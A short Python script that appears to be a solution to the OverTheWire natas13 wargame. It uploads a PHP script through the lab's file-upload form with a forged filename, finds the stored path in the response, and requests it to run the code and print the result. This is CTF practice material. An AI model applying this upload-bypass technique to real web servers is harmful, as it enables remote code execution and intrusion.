import requests
import re

URL = "http://natas13.natas.labs.overthewire.org"
AUTH = ("natas13", "<password>")

DUMMY_IMAGE = "./image.jpg"

def getScriptUploadedPath(text):
    match = re.search(r'upload/\w+\.php', text) # e.g. upload/xesc2yioku.php
    path = match.group()
    if path:
        return URL + "/" + path

def scriptContent():
    with open('./getpass.php', "rb") as file:
        data = file.read()
    return data.decode()

def inspect():
    data={"filename": "getpass.php", "MAX_FILE_SIZE": "1000"}
    files={"uploadedfile": ("getpass.php", scriptContent())}
    response = requests.post(url=URL, auth=AUTH, data=data, files=files)

    if path := getScriptUploadedPath(response.text):
        response = requests.get(url=path, auth=AUTH)
        print(response.text)
    else:
        print("No path found for uploaded script")

inspect()